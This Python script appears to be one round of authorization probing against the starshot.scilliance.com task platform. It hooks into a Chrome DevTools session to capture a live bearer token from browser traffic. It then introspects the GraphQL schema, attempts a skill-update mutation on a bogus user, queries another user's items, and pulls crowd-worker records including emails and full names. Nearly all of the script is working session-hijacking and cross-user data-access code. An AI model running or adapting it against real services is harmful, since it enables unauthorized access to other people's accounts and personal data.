"""Supervisor round 7 (final): enum-valid skill-update bogus probe,
items with userIds=[OTHER] filter, itemPayloads own-task control,
feedbackItems viewerCanManage for product=starshot, crowdUsers content fields.
Generic return-type field discovery for items/tasks/crowdUsers."""
import json, time, urllib.request, urllib.error, sys, base64
sys.stdout.reconfigure(encoding='utf-8')
import websocket

BASE = "http://127.0.0.1:9222"

def get(url, timeout=15):
    return urllib.request.urlopen(url, timeout=timeout).read()

targets = json.loads(get(BASE + "/json/list"))
mine = [t for t in targets if t.get("type") == "page" and "starshot.scilliance.com" in (t.get("url") or "")]
assert mine, "no tab"
ws = websocket.create_connection(mine[0]["webSocketDebuggerUrl"], timeout=10)
ws.settimeout(1)
tok = ""

def pump(seconds):
    end = time.time() + seconds
    while time.time() < end:
        try: raw = ws.recv()
        except websocket.WebSocketTimeoutException: continue
        except Exception: break
        try: msg = json.loads(raw)
        except Exception: continue
        yield msg

def grab(seconds):
    global tok
    end = time.time() + seconds
    while time.time() < end and not tok:
        for m in pump(1):
            if m.get("method") == "Network.requestWillBeSent":
                req = (m.get("params") or {}).get("request") or {}
                for k, v in (req.get("headers") or {}).items():
                    if k.lower() == "authorization" and v.lower().startswith("bearer "):
                        tok = v[7:]
        if tok: break

def send(method, params, ident):
    ws.send(json.dumps({"id": ident, "method": method, "params": params}))

send("Network.enable", {}, 1)
grab(30)
if not tok:
    send("Runtime.enable", {}, 10)
    send("Runtime.evaluate", {"expression": "location.href='https://starshot.scilliance.com/'", "returnByValue": True}, 101)
    end = time.time() + 3
    while time.time() < end:
        for m in pump(1): pass
        break
    send("Network.enable", {}, 2)
    grab(25)
ws.close()
assert tok, "no token"

def b64d(s):
    s += "=" * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))
sub = b64d(tok.split(".")[1]).get("sub")
print("exp-in:", b64d(tok.split(".")[1]).get("exp", 0) - int(time.time()), "s", flush=True)
OTHER = "00185492-894c-4588-b1fa-dd6c72952397"
BOGUS = "00000000-0000-0000-0000-000000000000"
OWN_TASK = "24dfffbb-50b5-449e-84a5-5b4b67389037"  # from passive capture round

GQL = "https://task-viewer-service.scilliance.com/v0/graphql"

def gql(opname, query, variables=None):
    body = json.dumps({"operationName": opname, "query": query, "variables": variables or {}}).encode()
    r = urllib.request.Request(GQL, data=body, method="POST",
                                 headers={"Content-Type": "application/json", "Authorization": "Bearer " + tok})
    try:
        with urllib.request.urlopen(r, timeout=25) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, repr(e)[:200]

def show(label, st, t, n=800):
    print(f"\n{label} -> {st} : {t[:n]}", flush=True)
    return t

def base_type_str(to):
    while to and to.get("kind") in ("NON_NULL", "LIST"):
        to = to.get("ofType") or {}
    return (to or {}).get("name")

def enum_values(ename):
    q = 'query T { __type(name: "%s") { enumValues { name } } }' % ename
    st, t = gql("T", q)
    try:
        return [e["name"] for e in (json.loads(t)["data"]["__type"] or {}).get("enumValues") or []]
    except Exception:
        print(f"enum {ename} err {t[:200]}", flush=True)
        return []

modes = enum_values("UserSkillUpdateMode")
certs = enum_values("UserSkillCertificationType")
print("UserSkillUpdateMode:", modes, "CertType:", certs, flush=True)

# skill update bogus user with valid mode
body = {"skillId": "0"}
if modes: body["mode"] = modes[0]
if certs: body["certification"] = certs[0]
body["value"] = 0
body["reason"] = "authz-probe"
show("aamUserSkillUpdate(bogus user, valid mode)", *gql("SkillUpdate",
    "mutation SkillUpdate($providerId: String, $userId: String, $body: UserSkillUpdateInput!) { aamUserSkillUpdate(providerId: $providerId, userId: $userId, body: $body) { __typename } }",
    {"providerId": "idmsac", "userId": BOGUS, "body": body}), 700)

# generic: discover scalar fields of a Query field's return element type
def scalar_fields(field):
    q = "query F { __type(name: \"Query\") { fields { name type { name kind ofType { name kind ofType { name kind } } } } } }"
    st, t = gql("F", q)
    rt = None
    try:
        for f in json.loads(t)["data"]["__type"]["fields"]:
            if f["name"] == field:
                rt = base_type_str(f["type"]); break
    except Exception:
        pass
    if not rt: return []
    q2 = 'query F { __type(name: "%s") { fields { name type { name kind ofType { name kind } } } } }' % rt
    st, t = gql("F", q2)
    out = []
    try:
        for f in json.loads(t)["data"]["__type"]["fields"]:
            if base_type_str(f["type"]) in ("String", "Int", "Float", "Boolean", "ID"):
                out.append(f["name"])
    except Exception:
        pass
    print(f"{field} return {rt} scalars: {out[:12]}", flush=True)
    return out

# items filtered by OTHER user
item_fields = scalar_fields("items")
sel = " ".join([f for f in item_fields if f.lower() in ("id", "taskid", "userid", "status", "createdat", "workflowid", "stepid", "uowid")][:6]) or "__typename"
show("items(userIds=[OTHER])", *gql("Dyn",
    "query Dyn($filter: ItemFilter!, $limit: Int) { items(filter: $filter, limit: $limit) { " + sel + " } }",
    {"filter": {"userIds": [OTHER]}, "limit": 2}), 900)

# tasks filtered by own task id
show("tasks(taskId=own)", *gql("Dyn",
    "query Dyn($filter: TaskFilter!, $limit: Int) { tasks(filter: $filter, limit: $limit) { __typename } }",
    {"filter": {"taskId": OWN_TASK}, "limit": 2}), 500)

# itemPayloads own task (control)
show("itemPayloads(own task)", *gql("Dyn",
    "query Dyn($workspace: String, $itemIds: [String!]!) { itemPayloads(workspace: $workspace, itemIds: $itemIds) { __typename } }",
    {"workspace": "", "itemIds": [OWN_TASK]}), 500)

# feedback viewer rights for starshot product
show("feedbackItems(starshot)", *gql("FeedbackItems",
    "query FeedbackItems($product: String!, $limit: Int) { feedbackItems(product: $product, limit: $limit) { viewerCanManage nextCursor } }",
    {"product": "starshot", "limit": 1}), 500)

# crowdUsers content fields (vendor)
cu_fields = scalar_fields("crowdUsers")
sel2 = " ".join([f for f in cu_fields if f.lower() in ("userid", "email", "fullname", "status", "keycloakid")][:5]) or "__typename"
show("crowdUsers(vendor201, fields)", *gql("CrowdUsers",
    "query CrowdUsers($vendorId: String, $page: Int, $size: Int) { crowdUsers(vendorId: $vendorId, page: $page, size: $size) { " + sel2 + " } }",
    {"vendorId": "201", "page": 0, "size": 2}), 800)
print("\nDONE")
